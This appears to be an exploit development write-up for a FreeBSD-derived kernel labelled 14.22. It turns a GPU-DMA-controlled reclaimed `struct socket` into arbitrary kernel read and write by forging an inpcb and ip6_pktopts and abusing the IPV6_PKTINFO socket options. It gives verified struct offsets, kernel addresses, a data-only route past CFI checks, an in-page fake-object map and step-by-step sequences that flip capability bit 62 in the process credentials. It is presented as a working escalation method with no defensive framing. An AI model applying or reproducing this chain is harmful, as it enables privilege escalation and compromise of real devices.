# Socket weaponization: reclaimed `struct socket` → arbitrary kernel R/W → cap‑62 flip (14.22)

**Input primitive:** a freed physical page reclaimed by `socket()` spray, GPU‑DMA **readable
and writable** by us. We fully control the bytes of one live `struct socket` whose kernel VA
is known (physmap_base + phys of the reclaimed page). The fd for that socket is still ours.

**Recommended primitive (verified below, CFI‑free, data‑only, symmetric 20‑byte R/W):**
GPU‑overwrite `so_pcb` to a **fake `struct inpcb`** crafted inside the same controlled page,
keep the **real IPv6 protosw** in `so_proto`, point the fake inpcb's `in6p_outputopts` at a
**fake `ip6_pktopts`** (also in‑page) whose `ip6po_pktinfo` field = the kernel address we want.
Then `getsockopt(IPV6_PKTINFO)` reads 20 bytes from that address and
`setsockopt(IPV6_2292PKTINFO)` writes 20 bytes to it. Re‑aim by GPU‑rewriting one in‑page
pointer between syscalls.

---

## 1. Verified `struct socket` offsets (GPU‑write targets)

Source: `gc_cred_port_attach` (socreate, `0xffffffff807100f0`), `sonewconn`
(`0xffffffff80710770`), `so_create_sockbuf_locks_and_state` (`0xffffffff80710480`),
`so_proto_ctloutput_dispatch` (`0xffffffff80711160`).

| off | field | evidence |
|----|-------|----------|
| +0x04 | `so_type` (u16) | `*((u16*)so+2)=proto` in socreate |
| **+0x18** | **`so_pcb`** (inpcb*) | `sonewconn` logs `pcb %p`=`*(so+24)`; `ip6_ctloutput` does `v5=*(a1+24)` |
| **+0x28** | **`so_proto`** (protosw*) | `*(so+40)=port` in socreate; dispatch derefs `*(so+40)+0x58 → +0xC0` |
| +0xF0 | `so_rcv.sb_mtx` | `mtx_init(so+240,"so_rcv")` |
| +0x1E0 | `so_rcv.sb_hiwat`-ish | `soreserve(..,*(tmpl+340))` |
| +0x238 | `so_snd.sb_mtx` | `mtx_init(so+568,"so_snd")` |
| **+0x318** | **`so_cred`** (ucred*) | `*((u64*)so+99)=crhold(td_ucred)` → **this is our own `p_ucred`** |
| +0x330 | `so_gencnt` | `*((u64*)so+102)=++gencnt` |
| +0x368 | `so_fibnum` | `*(so+872)=fib` |

`so_cred` (+0x318) is set to `crhold(td->td_ucred)` at socket creation, i.e. the **same
refcounted object as our process `p_ucred`**. GPU‑reading +0x318 yields `U` = kaddr of our
ucred for free — the final write target is `U+0x60`.

## 2. Syscall path to the lever (CFI analysis)

`getsockopt/setsockopt(fd,level,name,…)` dispatcher = `mp4_module_exec_copyout`
(`0xffffffff807395d0`): `fget(fd)→*v21`=socket, then

* `level != -100` → `so_proto_ctloutput_dispatch(level, so, sopt, td)`
  (`0xffffffff80711160`): calls `(*(_QWORD*)(*(so+0x28)+0x58)+0xC0)(level,so,…)` =
  `so_proto->pr_usrreqs->pr_ctloutput`. **CFI‑guarded** (`__ROR8__(target-base,3)` jump‑table
  check). Because we leave `so_proto` pointing at the **real inet6 udp/tcp6 protosw**, this
  resolves to the real `ip6_ctloutput` (`0xffffffff80840130`) → **CFI passes, no gadget needed.**

So we never forge a function pointer. Everything downstream is pure data in our fake inpcb /
pktopts. (Forging `so_proto` or any `pr_usrreqs` slot is **rejected**: every dispatch here —
`so_proto_ctloutput_dispatch`, `so_proto_usrreq_dispatch_slot24`,
`so_proto_ioctl_or_socketop_dispatch` — is CFI‑checked.)

## 3. ip6_ctloutput → fake inpcb → fake pktopts (verified offsets)

`ip6_ctloutput(a1=so,…)`:
* `v5 = *(a1+0x18)` → **inpcb = our fake inpcb**.
* takes `rw_wlock(inpcb+0x180)` (INP_WLOCK) — zero the 32 bytes at **inpcb+0x180**; an
  uncontended rwlock=0 acquires/releases cleanly (fake inpcb is on no list).
* pktopts pointer = `*(inpcb+0x120)` (`in6p_outputopts`), confirmed in
  `ip6_pktopts_init_and_set` (`0xffffffff80841110`: locks `inp+0x180`, uses `*(inp+0x120)`;
  allocates 0xD0 only if null) and in the get path (`v28=*(v5+288)`). **Set inpcb+0x120 = &fake_pktopts**
  so the kernel uses ours.

Fake `ip6_pktopts` (0xD0 bytes) fields used (from `ipv6_pktopts_setsockopt_dispatch`
`0xffffffff808419e0` and the ip6_ctloutput get switch):
* **+0x10 `ip6po_pktinfo`** — pointer reused as both the 20‑byte read source and 20‑byte
  write destination.
* +0x18 `ip6po_rthdr`, +0x68, +0xC4 — other option pointers (optional, for variable‑length read).

## 4. The arbitrary WRITE (verified)

`setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTINFO /*opt 19*/, src20, 20)`:
`ip6_ctloutput` copyin's our 20 bytes to a kernel buffer, then
`ip6_pktopts_init_and_set → ipv6_pktopts_setsockopt_dispatch(19, src20, 20, pktopts,…)`.
Case 19 (`0xffffffff808419e0`):

```
if (optlen != 20) return EINVAL;
LABEL_59: if (src[0]==0xFF) return EINVAL;        // in6_addr not multicast
          ifindex = *(u32*)(src+16);
          if (ifindex==0) goto LABEL_71;           // <-- no address validation
LABEL_71: dst = *(pktopts+0x10);                   // ip6po_pktinfo (OUR pointer)
          if (dst==0) dst = malloc(0x14), *(pktopts+0x10)=dst;
          bcopy(src /*20B*/, dst, 20);             // LABEL_74→LABEL_110
```

**Pre‑set `pktopts+0x10 = TARGET` (GPU) ⇒ a controlled 20‑byte write to TARGET**, constraints:
`src[0] != 0xFF`, `src[16..20] == 0` (ifindex). I.e. 16 freely chosen bytes at
TARGET..TARGET+0x10, then 4 forced‑zero bytes at TARGET+0x10..+0x14.

## 5. The arbitrary READ (verified)

`getsockopt(fd, IPPROTO_IPV6, IPV6_PKTINFO)`: get switch does `v28=*(inp+0x120)` then
sub‑reads `*(v28+0x10)` (ip6po_pktinfo) and copies out **20 bytes** (`v52=20`) to user.
Pre‑set `pktopts+0x10 = TARGET` ⇒ **20‑byte read of TARGET**. (For longer reads use
`IPV6_RTHDR` get: copyout `(*(ip6po_rthdr+1)+1)*8` bytes from `pktopts+0x18`.)

## 6. Flipping `p_ucred+0x60` cap‑62

1. GPU‑read `so` (+0x318) → `U` = kaddr of our `p_ucred`.
2. GPU‑write `pktopts+0x10 = U+0x60`; `getsockopt(IPV6_PKTINFO)` → read 20 bytes:
   `caps=*(U+0x60)` (8B), `*(U+0x68)` (8B), `*(U+0x70)` (4B).
3. Compute `newcaps = caps | (1<<62)`; also stage `cr_uid`/`cr_*uid` (U+0x04) = 0 if a full
   root cred is wanted (separate 20‑byte write at `U+0x00`).
4. GPU‑write `pktopts+0x10 = U+0x60`; `setsockopt(IPV6_2292PKTINFO, src20, 20)` with
   `src = [newcaps(8B) || orig *(U+0x68)(8B) || ifindex=0(4B)]`. Verify `low_byte(newcaps)!=0xFF`
   (else aim `TARGET=U+0x5F` and shift the window). The forced‑zero 4‑byte tail lands on
   `U+0x70..+0x74`; the step‑2 read confirms those bytes are already zero (ucred padding after
   the cap block) so the write has **zero collateral**. If not zero, split into two 20‑byte
   writes over windows whose zero‑tails cover benign fields.

Result: `ucred+0x60 |= 1<<62` on our live process cred → cap‑62 escalation.

## 7. Minimal in‑page fake‑object map (all GPU‑written into the reclaimed page)

```
socket (reclaimed page base P, kVA = physmap_base+phys):
  +0x18 so_pcb   = kVA + 0x400      (fake inpcb)
  +0x28 so_proto = <real inet6 udp6 protosw>   (leave intact; defeats CFI)
  +0x318 so_cred  -> read only (= our p_ucred U)
fake inpcb @ kVA+0x400:
  +0x120 in6p_outputopts = kVA + 0x600   (fake pktopts)
  +0x180 inp_lock        = 0 (32B zeroed rwlock)
  other bytes (inp_flags @+0x70, +0x74 etc.) = 0
fake pktopts @ kVA+0x600 (0xD0 zeroed, +8/+0xC0/+0xC8 = -1 as init does):
  +0x10 ip6po_pktinfo    = TARGET      (re-aim per op)
```

## 8. Rejected / fallback levers
* **so_proto / pr_usrreqs / pr_ctloutput fn‑pointer hijack → ROP:** blocked by CFI jump‑table
  checks on every socket dispatch. Not used.
* **so_cred → fake all‑powerful ucred (GPU‑write +0x318):** grants the *socket* god‑cred for
  cred‑gated socket ops, but does **not** change `p_ucred`; insufficient alone. Handy shortcut
  only.
* **fake `so_rcv.sb_mb` mbuf + `recv()`:** valid arbitrary READ but read‑only and needs a fake
  mbuf; the PKTINFO path is simpler and symmetric. Fallback only.

---

### Yield
**Recommended primitive:** keep the real inet6 protosw, GPU‑overwrite `so_pcb` (socket+0x18) to
an in‑page fake `struct inpcb` (`in6p_outputopts`=inpcb+0x120 → in‑page fake `ip6_pktopts`,
`inp_lock`=inpcb+0x180 zeroed). Put the kernel target in `ip6_pktopts.ip6po_pktinfo`
(pktopts+0x10). `getsockopt(IPPROTO_IPV6, IPV6_PKTINFO)` = 20‑byte arbitrary **read**;
`setsockopt(IPPROTO_IPV6, IPV6_2292PKTINFO, src20, 20)` with ifindex=0 & src[0]≠0xFF =
20‑byte arbitrary **write**. CFI‑free, data‑only, re‑aimable by GPU‑rewriting one pointer. Read
`so_cred` (socket+0x318) to get our `p_ucred` kaddr U, then read‑modify‑write 20 bytes at
`U+0x60` to set bit 62 (forced‑zero tail at U+0x70 verified benign). All offsets verified from
14.22 decompilation.
